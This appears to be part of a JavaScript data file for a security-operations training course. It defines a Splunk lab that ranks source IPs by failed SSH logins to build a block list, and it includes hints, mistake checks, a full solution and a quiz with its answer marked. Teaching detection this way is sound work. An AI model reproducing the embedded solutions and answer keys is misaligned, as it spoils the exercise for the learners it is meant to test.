  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main sourcetype=linux_secure "Failed password"', '| stats count by src_ip', '| where count > 10', '| sort -count'], steps: [
    { ln: 0, cap: 'Only failed SSH logins', add: [B('a', 12, 50, 'search', '5,980 events', 'm')] },
    { ln: 1, cap: 'Tally per IP', add: [B('b', 37, 50, 'stats', '214 IPs', 'p')], e: [['a', 'b']] },
    { ln: 2, cap: 'Keep IPs over 10 failures', add: [B('c', 62, 50, 'where', '9 IPs', 'a')], e: [['a', 'b'], ['b', 'c']] },
    { ln: 3, cap: 'Worst first: ready for the block list', add: [B('d', 88, 50, 'sort', 'worst first', 'g')], e: [['a', 'b'], ['b', 'c'], ['c', 'd']] }
  ] },
  task: { mode: 'spl', prompt: '**Final boss:** Search **index=main sourcetype=linux_secure "Failed password"**, count **by src_ip**, keep rows **where count > 10**, and **sort -count**.',
    accept: ['index=main sourcetype=linux_secure "Failed password" | stats count by src_ip | where count > 10 | sort -count'],
    mistakes: [
      [/where\s+count\s*>\s*10[^|]*\|\s*stats/i, 'where needs the count column, which only exists after stats. Put stats first.'],
      [/search\s+count\s*>/i, 'Use where to compare numbers in the table: | where count > 10'],
      [/sort\s+count/i, 'Worst first needs the minus: sort -count']
    ],
    hints: ['Four parts: search | stats | where | sort', '... | stats count by src_ip | where count > 10 | sort -_____'],
    sol: 'index=main sourcetype=linux_secure "Failed password" | stats count by src_ip | where count > 10 | sort -count', out: 'src_ip            count\n185.220.101.4      2110\n45.83.64.12         880\n103.77.192.5        402\n...  9 rows' },
  check: [
    { q: 'Why must stats come before where count > 10?', o: ['The count column only exists after stats builds it', 'where must always be last', 'Splunk reads right to left'], a: 0, why: 'Each pipe works on the output of the step before. Before stats there are only raw events, no count.' }
  ],
  soc: 'This is a real deliverable: a ranked, thresholded block list, built in one search, with your ATT&CK tag (T1110) on the ticket.' }
];

window.COACH.LABS.push(...L);
Object.assign(window.COACH.ROADMAP, {
  sc: ['Splunk dashboards', 'Sigma rules: write a detection', 'Phishing email analysis', 'Wireshark: read a capture'],
  bs: ['Boss: full incident write-up', 'Boss: cloud sign-in takeover', 'Boss: container breakout hunt']
});
})();
